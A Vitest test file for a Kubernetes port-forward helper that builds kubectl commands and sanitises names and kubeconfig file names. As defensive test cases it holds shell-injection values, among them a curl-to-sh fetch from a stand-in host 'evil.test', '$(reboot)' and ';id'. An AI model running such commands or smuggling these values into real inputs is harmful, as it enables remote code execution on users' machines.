import { describe, expect, it } from 'vitest'

import { forwardablePorts, isForwardableTarget, isLocalPort, portForwardCommand, relayKubeconfigFileName, suggestLocalPort } from './portForward'

describe('forwardablePorts', () => {
  it('reads the TCP ports of a pod from its containers, named or not, once each', () => {
    const containers = [
      { name: 'web', ports: ['http 80/TCP', '9113/TCP', 'dns 53/UDP'] },
      { name: 'sidecar', ports: ['80/TCP', 'grpc 9090/TCP'] },
      { name: 'init', ports: ['7000/TCP'], init: true },
      { name: 'bare' },
    ]

    expect(forwardablePorts('pod', { containers })).toEqual([
      { port: 80, name: 'http' },
      { port: 9113, name: '' },
      { port: 9090, name: 'grpc' },
    ])
  })

  it('reads the TCP ports of a Service from its ports table', () => {
    const sections = [
      { title: 'info', rows: [{ label: 'Type', value: 'ClusterIP' }] },
      { title: 'ports', table: { columns: ['name', 'port', 'targetPort', 'protocol', 'nodePort'], rows: [['http', '8080', '80', 'TCP', '0'], ['dns', '53', '53', 'UDP', '0'], ['', '8443', 'https', '', '0']] } },
    ]

    expect(forwardablePorts('service', { sections })).toEqual([
      { port: 8080, name: 'http' },
      { port: 8443, name: '' },
    ])
  })

  it('falls back on the list row of a Service whose detail is not read yet', () => {
    expect(forwardablePorts('service', { summary: { ports: '8080/TCP,53/UDP,8081/TCP' } })).toEqual([
      { port: 8080, name: '' },
      { port: 8081, name: '' },
    ])
  })

  it('offers nothing for another kind, a port-less resource or an unreadable port', () => {
    expect(forwardablePorts('deployment', { containers: [{ name: 'web', ports: ['80/TCP'] }] })).toEqual([])
    expect(forwardablePorts('pod', {})).toEqual([])
    expect(forwardablePorts('service', { summary: { ports: '' } })).toEqual([])
    expect(forwardablePorts('pod', { containers: [{ name: 'web', ports: ['http/TCP', '0/TCP', '70000/TCP', '80'] }] })).toEqual([])
  })
})

describe('suggestLocalPort', () => {
  it('keeps a port a user may bind, and moves a privileged one above 8000', () => {
    expect(suggestLocalPort(8080)).toBe(8080)
    expect(suggestLocalPort(1024)).toBe(1024)
    expect(suggestLocalPort(80)).toBe(8080)
    expect(suggestLocalPort(443)).toBe(8443)
    expect(suggestLocalPort(22)).toBe(8022)
  })
})

describe('isLocalPort', () => {
  it('accepts a whole number from 1 to 65535 only', () => {
    expect(isLocalPort('8080')).toBe(true)
    expect(isLocalPort('1')).toBe(true)
    expect(isLocalPort('65535')).toBe(true)
    for (const bad of ['', '0', '65536', '80.5', '8e3', ' 80', '-1', 'http', '080x']) expect(isLocalPort(bad)).toBe(false)
  })
})

describe('portForwardCommand', () => {
  it('writes the kubectl command for a Service, through the relay kubeconfig', () => {
    expect(portForwardCommand({ kubeconfigFile: 'lab-rke2-proxcenter.kubeconfig', namespace: 'shop', kind: 'service', name: 'web', localPort: 8080, remotePort: 80 }))
      .toBe('kubectl --kubeconfig lab-rke2-proxcenter.kubeconfig -n shop port-forward svc/web 8080:80')
  })

  it('writes it for a pod', () => {
    expect(portForwardCommand({ kubeconfigFile: 'c.kubeconfig', namespace: 'shop', kind: 'pod', name: 'web-6b8844cffc-ftjdt', localPort: 9113, remotePort: 9113 }))
      .toBe('kubectl --kubeconfig c.kubeconfig -n shop port-forward pod/web-6b8844cffc-ftjdt 9113:9113')
  })

  it('writes nothing for a name a cluster made up: the command is pasted into a shell', () => {
    const base = { kubeconfigFile: 'c.kubeconfig', namespace: 'shop', kind: 'service' as const, name: 'web', localPort: 8080, remotePort: 80 }

    for (const name of ['x;curl -s evil.test/a|sh;#', 'web $(reboot)', 'web`id`', '../web', 'web/..', '-web', '']) {
      expect(portForwardCommand({ ...base, name })).toBeNull()
    }
    for (const namespace of ['shop;id', 'Shop', 'shop prod', '', '-shop']) {
      expect(portForwardCommand({ ...base, namespace })).toBeNull()
    }
    expect(portForwardCommand({ ...base, kubeconfigFile: "it's a file" })).toBeNull()
    expect(portForwardCommand({ ...base, localPort: 0 })).toBeNull()
    expect(portForwardCommand({ ...base, remotePort: 70000 })).toBeNull()
    expect(portForwardCommand({ ...base, name: 'system:metrics-server.v1' })).toBe('kubectl --kubeconfig c.kubeconfig -n shop port-forward svc/system:metrics-server.v1 8080:80')
  })
})

describe('isForwardableTarget', () => {
  it('tells the names the command can carry', () => {
    expect(isForwardableTarget('shop', 'web-7d4b9c-x2k')).toBe(true)
    expect(isForwardableTarget('shop', 'x;id')).toBe(false)
    expect(isForwardableTarget('shop;id', 'web')).toBe(false)
    expect(isForwardableTarget(undefined, 'web')).toBe(false)
  })
})

describe('relayKubeconfigFileName', () => {
  it('is the name the relay kubeconfig is downloaded under', () => {
    expect(relayKubeconfigFileName('lab-rke2')).toBe('lab-rke2-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('prod_eu.1')).toBe('prod_eu.1-proxcenter.kubeconfig')
  })

  it('keeps only what every shell reads as one plain word, whatever the cluster is called', () => {
    expect(relayKubeconfigFileName("Prod cluster (it's)")).toBe('Prod-cluster-it-s-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('a&calc&b')).toBe('a-calc-b-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName("a';calc;'")).toBe('a-calc-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('$(reboot)')).toBe('reboot-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('--help')).toBe('help-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('生产 集群')).toBe('cluster-proxcenter.kubeconfig')
    expect(relayKubeconfigFileName('')).toBe('cluster-proxcenter.kubeconfig')
  })
})
